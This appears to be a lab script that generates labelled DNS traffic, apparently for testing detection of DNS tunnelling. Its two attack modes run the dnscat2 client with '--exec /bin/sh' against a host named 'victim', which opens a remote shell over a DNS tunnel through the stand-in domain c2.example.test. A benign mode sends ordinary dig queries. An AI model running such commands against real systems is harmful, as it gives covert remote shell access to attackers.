sleep 6
V=$(getent hosts victim | awk '{print $1}')
case "$1" in
 attack-domain) timeout 25 /opt/dnscat2/client/dnscat --dns server=$V,port=53,domain=c2.example.test --exec /bin/sh --max-retransmits 20; rc=$? ;;
 attack-direct) timeout 25 /opt/dnscat2/client/dnscat --dns server=$V,port=53 --exec /bin/sh --max-retransmits 20; rc=$? ;;
 benign) for n in www.example.test mail.example.test d3f1a9c0.cdn.example.test 5f2b9c1e7a3d4e6f.telemetry.example.test _ldap._tcp.dc.example.test; do for t in A TXT MX CNAME; do dig +tries=1 +time=1 @$V $n $t >/dev/null; done; done; exit 0 ;;
 *) echo "unknown mode $1"; exit 2;;
esac
[ "$rc" = 124 ] && exit 0; exit $rc
